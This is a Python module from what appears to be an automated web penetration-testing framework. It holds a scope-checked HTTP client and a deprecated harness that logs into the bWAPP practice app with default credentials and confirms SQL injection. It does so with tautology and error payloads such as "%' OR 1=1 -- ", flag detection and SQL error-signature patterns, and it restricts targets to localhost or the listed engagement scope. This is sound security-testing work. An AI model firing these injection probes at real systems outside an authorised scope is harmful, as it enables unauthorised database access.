"""
Legacy local SQLi harness and shared lightweight HTTP exchange helpers.

``run_local_sqli_agent`` is a deprecated legacy benchmark/unit-test harness
helper retained only for backwards compatibility. Production assessments use
``ravage.agent_core.ai_agent.run_ai_web_agent`` and the unified graph
orchestrator in ``ravage.agent_core.autonomous_graph.entrypoint``.

``HttpExchange`` and ``UrllibHttpClient`` remain active shared utilities
(for example, imported by ``ravage.benchmark`` and test fixtures).
"""

from __future__ import annotations

import html
import json
import re
import sqlite3
import urllib.error
import urllib.parse
import urllib.request
import warnings
from dataclasses import dataclass
from pathlib import Path
from typing import IO, Protocol

from pentest_schemas import Scope
from ravage.dry_run import (
    PageProbe,
    RouteParam,
    RouteProbe,
    discover_bwapp_routes,
    parse_openapi_routes,
)
from ravage.run_data.brief import load_engagement_brief

HTTP_OK = 200
_REDIRECT_CODES = {301, 302, 303, 307, 308}
_MAX_REDIRECTS = 5
_FLAG_PATTERN = re.compile(r"(?i)\bflag\{[^}]+\}")
_SQL_ERROR_PATTERN = re.compile(
    r"(?i)("
    r"you have an error in your sql syntax"
    r"|sqlite3\.operationalerror"
    r"|unrecognized token"
    r"|syntax error at or near"
    r"|unterminated quoted string"
    r"|unclosed quotation mark"
    r"|pg_query\("
    r"|psycopg2\."
    r"|mysql_fetch"
    r"|mariadb server version"
    r"|ora-\d{5}"
    r"|odbc.*sql"
    r"|sqlstate\["
    r")"
)


@dataclass(frozen=True)
class HttpExchange:
    method: str
    url: str
    status_code: int | None
    body: str
    headers: dict[str, str] | None = None
    request_body: str | None = None
    error: str | None = None

    def to_json(self) -> dict[str, object]:
        return {
            "method": self.method,
            "url": self.url,
            "status_code": self.status_code,
            "body": self.body,
            "headers": self.headers or {},
            "request_body": self.request_body or "",
            "error": self.error,
        }


class _HttpClient(Protocol):
    def get(self, url: str) -> HttpExchange: ...

    def post_form(self, url: str, data: dict[str, str]) -> HttpExchange: ...

    def post_json(self, url: str, data: dict[str, str]) -> HttpExchange: ...


@dataclass
class LocalAgentSettings:
    db_path: Path | None = None
    profile: str = "openapi"
    stdout: IO[str] | None = None
    http_client: _HttpClient | None = None
    allow_remote_target: bool = False


class UrllibHttpClient:
    def __init__(
        self,
        *,
        target_url: str = "",
        scope: Scope | None = None,
        allow_remote_target: bool = False,
        address_resolver=None,
    ) -> None:
        self.target_url = target_url
        self.scope = scope
        self.allow_remote_target = allow_remote_target
        self.address_resolver = address_resolver
        self._pinned_addresses: dict[tuple[str, int], tuple[str, ...]] = {}

    def get(self, url: str) -> HttpExchange:
        return self._request("GET", url)

    def post_form(self, url: str, data: dict[str, str]) -> HttpExchange:
        body = urllib.parse.urlencode(data)
        return self._request(
            "POST",
            url,
            body=body.encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            request_body=body,
        )

    def post_json(self, url: str, data: dict[str, str]) -> HttpExchange:
        body = json.dumps(data, sort_keys=True)
        return self._request(
            "POST",
            url,
            body=body.encode(),
            headers={"Content-Type": "application/json"},
            request_body=body,
        )

    def _request(
        self,
        method: str,
        url: str,
        *,
        body: bytes | None = None,
        headers: dict[str, str] | None = None,
        request_body: str = "",
    ) -> HttpExchange:
        current_url = url
        opener = urllib.request.build_opener(_NoRedirectHandler())
        for _redirect_count in range(_MAX_REDIRECTS + 1):
            scope_error = self._scope_error(current_url)
            if scope_error:
                return HttpExchange(
                    method=method,
                    url=current_url,
                    status_code=None,
                    body="",
                    error=scope_error,
                )
            connection_url, host_header, dns_error = self._connection_target(current_url)
            if dns_error:
                return HttpExchange(
                    method=method,
                    url=current_url,
                    status_code=None,
                    body="",
                    error=dns_error,
                )
            request_headers = dict(headers or {})
            if host_header:
                request_headers["Host"] = host_header
            try:
                request = urllib.request.Request(
                    connection_url,
                    data=body,
                    method=method,
                    headers=request_headers,
                )
                with opener.open(request, timeout=10) as response:  # noqa: S310 - URL is scope checked.
                    text = response.read().decode("utf-8", errors="replace")
                    return HttpExchange(
                        method=method,
                        url=current_url,
                        status_code=response.status,
                        body=text,
                        headers=dict(response.headers.items()),
                        request_body=request_body,
                    )
            except urllib.error.HTTPError as exc:
                if exc.code in _REDIRECT_CODES:
                    location = exc.headers.get("Location")
                    if location:
                        current_url = urllib.parse.urljoin(current_url, location)
                        continue
                text = exc.read().decode("utf-8", errors="replace")
                return HttpExchange(
                    method=method,
                    url=current_url,
                    status_code=exc.code,
                    body=text,
                    headers=dict(exc.headers.items()),
                    request_body=request_body,
                    error=str(exc),
                )
            except Exception as exc:  # noqa: BLE001 - client returns structured errors.
                return HttpExchange(
                    method=method,
                    url=current_url,
                    status_code=None,
                    body="",
                    request_body=request_body,
                    error=str(exc),
                )
        return HttpExchange(
            method=method,
            url=current_url,
            status_code=None,
            body="",
            request_body=request_body,
            error=f"redirect limit exceeded ({_MAX_REDIRECTS})",
        )

    def _scope_error(self, url: str) -> str:
        if self.scope is None:
            return ""
        if any(_url_within_prefix(url, str(item)) for item in self.scope.in_scope):
            return ""
        return "target URL must be listed in engagement scope"

    def _connection_target(self, url: str) -> tuple[str, str, str]:
        if self.address_resolver is None:
            return url, "", ""
        parsed = urllib.parse.urlparse(url)
        host = parsed.hostname or ""
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        resolved = tuple(self.address_resolver(host, port))
        key = (host, port)
        pinned = self._pinned_addresses.get(key)
        if pinned is None:
            pinned = resolved
            self._pinned_addresses[key] = pinned
            resolved = tuple(self.address_resolver(host, port))
        if resolved != pinned:
            return url, "", "DNS resolution changed outside pinned scope"
        if not pinned:
            return url, "", "DNS resolution returned no addresses"
        address = pinned[0]
        if ":" in address and not address.startswith("["):
            address = f"[{address}]"
        netloc = address
        if parsed.port is not None:
            netloc = f"{netloc}:{parsed.port}"
        connection_url = urllib.parse.urlunparse(parsed._replace(netloc=netloc))
        return connection_url, parsed.netloc, ""


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args: object, **kwargs: object) -> None:
        del args, kwargs
        return None


def _url_within_prefix(url: str, prefix: str) -> bool:
    normalized = prefix.rstrip("/")
    return url == normalized or url.startswith(
        (normalized + "/", normalized + "?", normalized + "#")
    )


def run_local_sqli_agent(
    *,
    brief_path: Path,
    target_url: str,
    settings: LocalAgentSettings,
) -> None:
    """
    Legacy benchmark harness helper for deterministic SQLi probe verification.

    Deprecated for production security assessments; use
    ``ravage.agent_core.ai_agent.run_ai_web_agent`` or
    ``ravage.agent_core.autonomous_graph.entrypoint`` instead.
    """
    warnings.warn(
        "run_local_sqli_agent is a legacy benchmark harness helper; use "
        "ravage.agent_core.ai_agent.run_ai_web_agent for production assessments",
        DeprecationWarning,
        stacklevel=2,
    )
    if not settings.allow_remote_target and not target_url.startswith(
        ("http://127.", "http://localhost")
    ):
        message = "local SQLi agent only runs against localhost targets by default"
        raise ValueError(message)
    if settings.allow_remote_target:
        text = Path(brief_path).read_text(encoding="utf-8")
        if target_url not in text:
            raise ValueError("target URL must be listed in engagement scope")

    if load_engagement_brief(brief_path).roe.no_destructive_actions:
        raise ValueError("no_destructive_actions prohibits this active SQLi runner")
    stdout = settings.stdout
    client = settings.http_client or UrllibHttpClient(target_url=target_url)
    if stdout is not None:
        stdout.write(f"[plan] mode=real-agent agent=local-sqli profile={settings.profile}\n")

    if settings.profile == "bwapp":
        route = _discover_bwapp_sqli_route(client, target_url, stdout)
    else:
        route = _discover_openapi_sqli_route(client, target_url, stdout)

    if stdout is not None:
        stdout.write("[state] exploit_started\n")
    payload = _confirm_route_sqli(client, target_url, route, stdout)
    if stdout is not None:
        if payload is not None:
            stdout.write("[finding] confirmed sql_injection\n")
            proof = payload.get("proof")
            if (
                isinstance(proof, dict)
                and proof.get("impact_description")
                == "Confirmed SQL injection by flag_disclosure."
            ):
                stdout.write("[proof] flag_disclosure\n")
            stdout.write("[done] confirmed_findings=1\n")
        else:
            stdout.write("[done] confirmed_findings=0\n")

    if settings.db_path is not None:
        settings.db_path.parent.mkdir(parents=True, exist_ok=True)
        with sqlite3.connect(settings.db_path) as conn:
            conn.execute("CREATE TABLE IF NOT EXISTS findings (status TEXT, payload_json TEXT)")
            if payload is not None:
                conn.execute(
                    "INSERT INTO findings(status, payload_json) VALUES (?, ?)",
                    ("confirmed", json.dumps(payload, sort_keys=True)),
                )


def _discover_bwapp_sqli_route(
    client: _HttpClient,
    target_url: str,
    stdout: IO[str] | None,
) -> RouteProbe:
    base_url = target_url.rstrip("/") + "/"
    login_url = urllib.parse.urljoin(base_url, "login.php")
    login = client.get(login_url)
    if stdout is not None and login.status_code == HTTP_OK:
        stdout.write("[recon] login form discovered\n")
    client.post_form(login_url, {"login": "bee", "password": "bug"})
    if stdout is not None:
        stdout.write(f"[tool:http_post] POST {login_url}\n")
    portal_url = urllib.parse.urljoin(base_url, "portal.php")
    portal = client.get(portal_url)
    routes = discover_bwapp_routes(
        base_url,
        (
            PageProbe(
                path="portal.php",
                url=portal_url,
                status_code=portal.status_code,
                body=portal.body,
                error=portal.error,
            ),
        ),
    )
    route = next(
        (item for item in routes if "sqli" in item.path),
        RouteProbe("GET", "sqli_1.php", [RouteParam("title")]),
    )
    if stdout is not None:
        stdout.write(f"[recon] discovered {route.method} {route.path}\n")
    return route


def _discover_openapi_sqli_route(
    client: _HttpClient,
    target_url: str,
    stdout: IO[str] | None,
) -> RouteProbe:
    base_url = target_url.rstrip("/") + "/"
    spec = client.get(urllib.parse.urljoin(base_url, "openapi.json"))
    routes = parse_openapi_routes(spec.body)
    enriched: list[RouteProbe] = []
    root_body = ""
    for route in routes:
        if route.method == "POST" and not route.params:
            if not root_body:
                root_body = client.get(base_url).body
            names = re.findall(r"JSON\.stringify\(\{\s*([A-Za-z_][A-Za-z0-9_]*)\s*:", root_body)
            if names:
                route = RouteProbe(
                    route.method,
                    route.path,
                    [RouteParam(name, "body") for name in names],
                )
        enriched.append(route)
        if stdout is not None and route.params:
            names = ",".join(param.name for param in route.params)
            stdout.write(f"[recon] discovered {route.method} {route.path} params={names}\n")
    return next(
        (route for route in enriched if route.params and route.method in {"GET", "POST"}),
        RouteProbe("GET", "/search", [RouteParam("q")]),
    )


def _normalize_reflection(body: str, probe_value: str) -> str:
    """Strip raw and HTML-escaped probe input so simple reflection is not mistaken for SQLi."""
    normalized = body
    for token in (probe_value, html.escape(probe_value, quote=True), urllib.parse.quote(probe_value)):
        if token:
            normalized = normalized.replace(token, "")
    return normalized


def _confirm_route_sqli(
    client: _HttpClient,
    target_url: str,
    route: RouteProbe,
    stdout: IO[str] | None,
) -> dict[str, object] | None:
    base_url = target_url.rstrip("/") + "/"
    path = route.path.split("?", 1)[0]
    endpoint_url = urllib.parse.urljoin(base_url, path.lstrip("/"))
    param_name = route.params[0].name if route.params else "q"

    def _probe(value: str, *, log_post: bool = False) -> HttpExchange:
        if route.method == "POST":
            exchange = client.post_json(endpoint_url, {param_name: value})
            if log_post and stdout is not None:
                stdout.write(f"[tool:http_post_json] POST {endpoint_url} json_keys={param_name}\n")
            return exchange
        query_url = endpoint_url + "?" + urllib.parse.urlencode({param_name: value})
        return client.get(query_url)

    baseline_value = "baseline"
    true_value = "private' -- " if route.method == "POST" else "%' OR 1=1 -- "
    false_value = "definitely-missing' -- " if route.method == "POST" else "%' AND 1=2 -- "
    error_value = "'"

    baseline_resp = _probe(baseline_value)
    true_resp = _probe(true_value, log_post=True)
    false_resp = _probe(false_value)
    error_resp = _probe(error_value)

    flag_disclosed = (
        true_resp.status_code is not None
        and bool(_FLAG_PATTERN.search(true_resp.body))
        and not bool(_FLAG_PATTERN.search(baseline_resp.body))
    )
    if flag_disclosed:
        return {
            "endpoint": {"url": endpoint_url, "params": [{"name": param_name}]},
            "proof": {
                "impact_description": "Confirmed SQL injection by flag_disclosure.",
                "response_final": true_resp.body,
            },
        }

    norm_baseline = _normalize_reflection(baseline_resp.body, baseline_value)
    norm_true = _normalize_reflection(true_resp.body, true_value)
    norm_false = _normalize_reflection(false_resp.body, false_value)
    boolean_delta = (
        true_resp.status_code == HTTP_OK
        and true_resp.error is None
        and false_resp.status_code == HTTP_OK
        and false_resp.error is None
        and norm_true != norm_false
        and norm_true != norm_baseline
        and len(norm_true) > len(norm_false)
    )
    if boolean_delta:
        return {
            "endpoint": {"url": endpoint_url, "params": [{"name": param_name}]},
            "proof": {
                "impact_description": "Confirmed SQL injection by boolean_response_delta.",
                "response_final": true_resp.body,
            },
        }

    sql_error_observed = (
        error_resp.status_code is not None
        and bool(_SQL_ERROR_PATTERN.search(error_resp.body))
        and not bool(_SQL_ERROR_PATTERN.search(baseline_resp.body))
    )
    if sql_error_observed:
        return {
            "endpoint": {"url": endpoint_url, "params": [{"name": param_name}]},
            "proof": {
                "impact_description": "Confirmed SQL injection by sql_error_signature.",
                "response_final": error_resp.body,
            },
        }

    return None
